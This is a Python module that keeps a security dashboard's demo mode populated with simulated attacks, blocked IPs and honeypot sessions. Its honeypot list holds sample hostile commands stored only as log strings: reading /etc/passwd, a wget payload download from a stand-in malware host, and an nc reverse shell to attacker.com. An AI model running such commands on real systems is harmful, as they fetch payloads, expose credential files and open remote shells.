"""
Demo Mode Booster - Ensures demo mode has active threat data
"""

import threading
import time
import random
from datetime import datetime

class DemoModeBooster:
    def __init__(self, db, simulator):
        self.db = db
        self.simulator = simulator
        self.running = False
        self.thread = None
    
    def start(self):
        if not self.running:
            self.running = True
            self.thread = threading.Thread(target=self._boost_loop, daemon=True)
            self.thread.start()
            print("[DemoBooster] Started - ensuring demo data")
    
    def stop(self):
        self.running = False
    
    def _boost_loop(self):
        """Ensure demo mode always has fresh data"""
        while self.running:
            try:
                # Check if we need more demo data
                stats = self.db.get_attack_stats()
                
                # If low on attacks, generate some
                if stats['total_attacks'] < 20:
                    self._generate_demo_burst()
                
                # Ensure we have blocked IPs
                blocked = self.db.get_blocked_ips()
                if len(blocked) < 5:
                    self._generate_blocked_ips()
                
                # Ensure honeypot activity
                honeypot_logs = self.db.get_honeypot_logs(limit=10)
                if len(honeypot_logs) < 5:
                    self._generate_honeypot_activity()
                
                time.sleep(30)  # Check every 30 seconds
                
            except Exception as e:
                print(f"[DemoBooster] Error: {e}")
                time.sleep(10)
    
    def _generate_demo_burst(self):
        """Generate a burst of demo attacks"""
        ips = ['45.142.212.61', '185.220.101.32', '103.253.145.28']
        types = ['directory_scan', 'brute_force', 'sql_injection', 'xss_attack']
        targets = ['/admin', '/login', '/api', '/database']
        
        for _ in range(15):
            ip = random.choice(ips)
            attack_type = random.choice(types)
            target = random.choice(targets)
            self.simulator.simulate_specific_attack(ip, attack_type, target)
            time.sleep(0.1)
        
        print("[DemoBooster] Generated demo attack burst")
    
    def _generate_blocked_ips(self):
        """Ensure we have blocked IPs for demo"""
        demo_ips = [
            ('45.142.212.61', 'Brute force attack'),
            ('185.220.101.32', 'Port scanning'),
            ('103.253.145.28', 'SQL injection attempt'),
            ('91.219.237.244', 'Directory traversal'),
            ('194.67.93.18', 'Malicious bot')
        ]
        
        for ip, reason in demo_ips:
            self.db.log_blocked_ip(ip, reason)
        
        print("[DemoBooster] Generated blocked IPs")
    
    def _generate_honeypot_activity(self):
        """Generate honeypot interactions"""
        ips = ['45.142.212.61', '185.220.101.32', '103.253.145.28']
        commands = [
            'ls -la',
            'cat /etc/passwd',
            'wget http://malware.com/payload.sh',
            'nc -e /bin/sh attacker.com 4444',
            'python -c "import os; os.system(\'whoami\')"'
        ]
        
        for _ in range(8):
            ip = random.choice(ips)
            command = random.choice(commands)
            self.db.log_honeypot_interaction(ip, command, 'ssh')
            time.sleep(0.1)
        
        print("[DemoBooster] Generated honeypot activity")